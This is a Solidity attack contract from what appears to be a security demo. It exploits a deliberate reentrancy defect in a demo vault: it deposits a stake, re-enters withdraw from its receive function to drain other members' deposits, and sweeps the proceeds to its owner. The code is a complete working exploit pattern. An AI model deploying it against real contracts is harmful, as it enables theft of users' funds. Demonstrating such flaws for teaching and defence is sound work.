// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IDemoVault} from "./IDemoVault.sol";

/// @title ReentrancyAttacker
/// @notice ATTACK CONTRACT FOR THE DEMO. Exploits defect 1 of `VaultCore`: it deposits a stake,
///         withdraws it, and calls `withdraw` again from its `receive` for as long as the vault
///         can pay, so it is paid its stake many times over out of other members' deposits.
/// @dev Works against either twin through `IDemoVault`. A revert of the inner call is passed on
///      unchanged, so against the guarded twin the transaction fails with the guard's own error.
contract ReentrancyAttacker {
    IDemoVault public immutable VAULT;
    address public immutable OWNER;

    /// @notice What this contract deposited and asks for on every (re)entry.
    uint256 public stake;
    uint256 public reentries;

    error NotOwner();
    error TransferFailed();

    constructor(IDemoVault vault) {
        VAULT = vault;
        OWNER = msg.sender;
    }

    /// @notice Step 1: become a member with `msg.value`.
    function prime() external payable {
        stake += msg.value;
        VAULT.deposit{value: msg.value}();
    }

    /// @notice Step 2: withdraw the stake and re-enter.
    function attack() external {
        if (msg.sender != OWNER) revert NotOwner();
        reentries = 0;
        VAULT.withdraw(stake);
    }

    receive() external payable {
        if (msg.sender == address(VAULT) && address(VAULT).balance >= stake) {
            ++reentries;
            VAULT.withdraw(stake);
        }
    }

    function sweep() external {
        if (msg.sender != OWNER) revert NotOwner();
        (bool ok,) = OWNER.call{value: address(this).balance}("");
        if (!ok) revert TransferFailed();
    }
}
